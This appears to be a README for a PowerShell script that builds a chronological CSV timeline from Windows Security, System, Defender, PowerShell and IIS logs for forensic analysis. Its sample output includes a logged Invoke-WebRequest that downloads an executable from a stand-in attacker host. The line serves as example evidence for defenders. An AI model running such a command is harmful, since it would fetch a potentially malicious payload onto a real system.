# windows_timeliner.ps1 - MS Windows Timeline Builder

windows_timeliner.ps1 is a PowerShell script that collects and parses multiple Windows log sources to generate a unified, chronological CSV timeline. It fetch logs from Windows Events:
- Security
- System
- Application
- Windows Defender
- Powershell Activity
- Microsoft IIS

The script flags important events such as failed logins, malware events, powershell activity, producing a CSV file that is ready for forensic analysis.

## Usage:
```./windows_timeliner.ps1 "YYYY/MM/DD HH:MM:SS" "YYYY/MM/DD HH:MM:SS"```

## Usage Example:
```./windows_timeliner.ps1 "2025/12/31 20:00:00" "2025/12/31 21:00:00"```

## Output: 
```timeline_<hostname>.csv```

## Output Example:
```timeline_WIN2016.csv```

| Timestamp           | EventID | Event                                                                                                                | Source       | Flags             |
| ------------------- | --------|--------------------------------------------------------------------------------------------------------------------- | ------------ | ----------------- |
| 2025/12/31 20:08:19 | 4625    | An account failed to log on. Subject: Security ID: NULL SID Account Name: xxx ...                                    | Security     | FAILED_LOGIN      |
| 2025/12/31 20:09:29 | 4624    | An account was successfully logged on. Subject: Security ID: SYSTEM Account Name: xxx ...                            | Security     | SUCCESSFUL_LOGIN  |
| 2025/12/31 20:10:42 | 1116    | Microsoft Defender Antivirus has detected malware or other potentially unwanted software. ...                        | Defender     | MALWARE_DETECTED  |
| 2025/12/31 20:12:24 | 4104    | Creating Scriptblock text (1 of 1): Invoke-WebRequest h++p://hacking.evil.lab/x88aGH9z.exe -OutFile ...              | PowerShell   | PS_SCRIPTBLOCK    |
